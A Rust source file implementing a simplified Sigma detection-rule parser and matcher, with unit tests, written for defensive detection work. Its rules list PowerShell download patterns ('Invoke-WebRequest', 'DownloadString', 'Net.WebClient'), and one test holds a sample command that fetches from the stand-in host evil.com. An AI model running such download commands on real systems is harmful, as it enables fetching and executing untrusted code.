//! Sigma rule parser (subset)
//!
//! Parses a simplified Sigma rule format:
//! ```yaml
//! title: Suspicious PowerShell Download
//! id: rule-001
//! level: high
//! description: Detects PowerShell downloading files from the internet
//! tactic: execution
//! technique: T1059.001
//! detection:
//!   strings:
//!     - "Invoke-WebRequest"
//!     - "DownloadString"
//!     - "Net.WebClient"
//!   condition: any
//! ```

/// Sigma rule severity levels
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum SigmaLevel {
    Low,
    Medium,
    High,
    Critical,
}

impl std::str::FromStr for SigmaLevel {
    type Err = String;
    fn from_str(s: &str) -> Result<Self, Self::Err> {
        match s.trim().to_lowercase().as_str() {
            "low" => Ok(SigmaLevel::Low),
            "medium" => Ok(SigmaLevel::Medium),
            "high" => Ok(SigmaLevel::High),
            "critical" => Ok(SigmaLevel::Critical),
            _ => Err(format!("Unknown sigma level: {}", s)),
        }
    }
}

/// A parsed Sigma detection rule
#[derive(Debug, Clone)]
pub struct SigmaRule {
    pub title: String,
    pub id: String,
    pub level: SigmaLevel,
    pub description: String,
    pub tactic: String,
    pub technique: String,
    /// Strings to search for
    pub strings: Vec<String>,
    /// Condition: "any" (match any string) or "all" (match all strings)
    pub condition: String,
}

impl SigmaRule {
    /// Parse a Sigma rule from YAML-like text
    /// Supports a simplified subset of Sigma format
    pub fn parse(text: &str) -> Result<Self, String> {
        let mut title = String::new();
        let mut id = String::new();
        let mut level = SigmaLevel::Medium;
        let mut description = String::new();
        let mut tactic = String::new();
        let mut technique = String::new();
        let mut strings = Vec::new();
        let mut condition = String::from("any");
        let mut in_strings = false;

        for line in text.lines() {
            let trimmed = line.trim();
            if trimmed.is_empty() || trimmed.starts_with('#') {
                continue;
            }

            // Check if we're exiting the strings section
            if in_strings
                && !trimmed.starts_with('-')
                && !trimmed.starts_with('"')
                && !trimmed.starts_with('\'')
            {
                in_strings = false;
            }

            if let Some(value) = trimmed.strip_prefix("title:") {
                title = value
                    .trim()
                    .trim_matches('"')
                    .trim_matches('\'')
                    .to_string();
            } else if let Some(value) = trimmed.strip_prefix("id:") {
                id = value
                    .trim()
                    .trim_matches('"')
                    .trim_matches('\'')
                    .to_string();
            } else if let Some(value) = trimmed.strip_prefix("level:") {
                level = value.trim().parse().unwrap_or(SigmaLevel::Medium);
            } else if let Some(value) = trimmed.strip_prefix("description:") {
                description = value
                    .trim()
                    .trim_matches('"')
                    .trim_matches('\'')
                    .to_string();
            } else if let Some(value) = trimmed.strip_prefix("tactic:") {
                tactic = value
                    .trim()
                    .trim_matches('"')
                    .trim_matches('\'')
                    .to_string();
            } else if let Some(value) = trimmed.strip_prefix("technique:") {
                technique = value
                    .trim()
                    .trim_matches('"')
                    .trim_matches('\'')
                    .to_string();
            } else if let Some(value) = trimmed.strip_prefix("condition:") {
                condition = value
                    .trim()
                    .trim_matches('"')
                    .trim_matches('\'')
                    .to_string();
            } else if trimmed == "strings:" || trimmed.ends_with("strings:") {
                in_strings = true;
            } else if in_strings && (trimmed.starts_with("- ") || trimmed.starts_with('-')) {
                let value = trimmed
                    .trim_start_matches("- ")
                    .trim_matches('"')
                    .trim_matches('\'');
                if !value.is_empty() {
                    strings.push(value.to_string());
                }
            }
        }

        if title.is_empty() {
            return Err("Sigma rule missing title".into());
        }
        if strings.is_empty() {
            return Err("Sigma rule has no detection strings".into());
        }

        Ok(Self {
            title,
            id,
            level,
            description,
            tactic,
            technique,
            strings,
            condition,
        })
    }

    /// Evaluate this rule against file content
    /// Returns the number of matched strings
    pub fn evaluate(&self, content: &str) -> Vec<String> {
        let lower_content = content.to_lowercase();
        let mut matches = Vec::new();

        for pattern in &self.strings {
            let lower_pattern = pattern.to_lowercase();
            if lower_content.contains(&lower_pattern) {
                matches.push(pattern.clone());
            }
        }

        matches
    }

    /// Check if this rule matches the given content
    pub fn matches(&self, content: &str) -> bool {
        let matches = self.evaluate(content);
        if matches.is_empty() {
            return false;
        }

        match self.condition.as_str() {
            "any" => true,
            "all" => matches.len() == self.strings.len(),
            _ => !matches.is_empty(),
        }
    }
}

/// Parse multiple Sigma rules from a single text (separated by ---)
pub fn parse_rules(text: &str) -> Vec<Result<SigmaRule, String>> {
    text.split("---")
        .map(SigmaRule::parse)
        .filter(|r| match r {
            Ok(rule) => !rule.title.is_empty(),
            Err(_) => true,
        })
        .collect()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_parse_sigma_rule() {
        let yaml = r#"
title: Suspicious PowerShell Download
id: rule-001
level: high
description: Detects PowerShell downloading files
tactic: execution
technique: T1059.001
detection:
  strings:
    - "Invoke-WebRequest"
    - "DownloadString"
  condition: any
"#;
        let rule = SigmaRule::parse(yaml).unwrap();
        assert_eq!(rule.title, "Suspicious PowerShell Download");
        assert_eq!(rule.id, "rule-001");
        assert_eq!(rule.level, SigmaLevel::High);
        assert_eq!(rule.strings.len(), 2);
        assert_eq!(rule.strings[0], "Invoke-WebRequest");
    }

    #[test]
    fn test_sigma_evaluate_matches() {
        let rule = SigmaRule {
            title: "Test".into(),
            id: "1".into(),
            level: SigmaLevel::Medium,
            description: String::new(),
            tactic: String::new(),
            technique: String::new(),
            strings: vec!["Invoke-WebRequest".into(), "DownloadString".into()],
            condition: "any".into(),
        };

        let content = "powershell -c Invoke-WebRequest -Uri http://evil.com";
        let matches = rule.evaluate(content);
        assert_eq!(matches.len(), 1);
        assert!(rule.matches(content));
    }

    #[test]
    fn test_sigma_evaluate_no_match() {
        let rule = SigmaRule {
            title: "Test".into(),
            id: "1".into(),
            level: SigmaLevel::Medium,
            description: String::new(),
            tactic: String::new(),
            technique: String::new(),
            strings: vec!["Invoke-WebRequest".into()],
            condition: "any".into(),
        };

        assert!(!rule.matches("just normal text"));
    }

    #[test]
    fn test_sigma_condition_all() {
        let rule = SigmaRule {
            title: "Test".into(),
            id: "1".into(),
            level: SigmaLevel::Medium,
            description: String::new(),
            tactic: String::new(),
            technique: String::new(),
            strings: vec!["A".into(), "B".into()],
            condition: "all".into(),
        };

        assert!(rule.matches("contains A and also B"));
        assert!(!rule.matches("contains A only"));
    }

    #[test]
    fn test_parse_multiple_rules() {
        let text = r#"
title: Rule One
id: r1
level: low
detection:
  strings:
    - "pattern1"
  condition: any
---
title: Rule Two
id: r2
level: high
detection:
  strings:
    - "pattern2"
  condition: any
"#;
        let rules = parse_rules(text);
        let valid: Vec<_> = rules.into_iter().filter_map(|r| r.ok()).collect();
        assert_eq!(valid.len(), 2);
        assert_eq!(valid[0].title, "Rule One");
        assert_eq!(valid[1].title, "Rule Two");
    }
}
